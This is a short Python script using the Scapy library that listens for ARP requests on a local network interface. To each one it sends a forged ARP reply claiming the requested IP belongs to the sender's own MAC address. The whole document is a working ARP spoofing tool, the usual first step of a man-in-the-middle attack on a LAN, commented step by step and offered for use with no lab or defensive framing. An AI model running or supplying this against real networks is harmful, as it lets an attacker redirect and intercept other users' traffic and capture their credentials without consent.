from scapy.all import *
from scapy.layers.l2 import Ether, ARP
import time

# Get YOUR MAC address from the interface you're using.
# Change "eth0" to your actual interface (e.g. "wlan0", "ens33").

IFACE = "eth0"
MY_MAC = get_if_hwaddr(IFACE)
print(f"[*] Using interface: {IFACE}")
print(f"[*] My MAC address : {MY_MAC}")

def forge_arp_reply(packet):
    """
    Called for every captured ARP packet.
    If it's an ARP Request (op == 1), send a forged ARP Reply
    claiming the requested target IP is at OUR MAC address.
    """
    if not packet.haslayer(ARP):
        return
    arp = packet[ARP]

    # Only react to ARP Requests (op == 1)
    if arp.op != 1:
        return

    sender_ip  = arp.psrc      # who is asking
    sender_mac = arp.hwsrc     # their MAC
    target_ip  = arp.pdst      # the IP they are looking for

    print(f"[+] ARP Request: {sender_ip} ({sender_mac}) -> who-has {target_ip}")


    reply = Ether(src=MY_MAC, dst=sender_mac) / ARP(
        op=2,                  # ARP Reply
        psrc=target_ip,        # "I am the target IP they asked for"
        hwsrc=MY_MAC,          # "...and this is my MAC"
        pdst=sender_ip,        # send to the requester
        hwdst=sender_mac       # at their MAC
    )

    sendp(reply, iface=IFACE, verbose=False)
    print(f"[>] Forged ARP Reply sent: {target_ip} is-at {MY_MAC} -> {sender_ip}")

# Start sniffing. filter="arp" limits capture to ARP frames.
# store=False avoids keeping packets in memory.

print("[*] Listening for ARP requests... (Ctrl+C to stop)")
sniff(filter="arp", prn=forge_arp_reply, store=False, iface=IFACE)
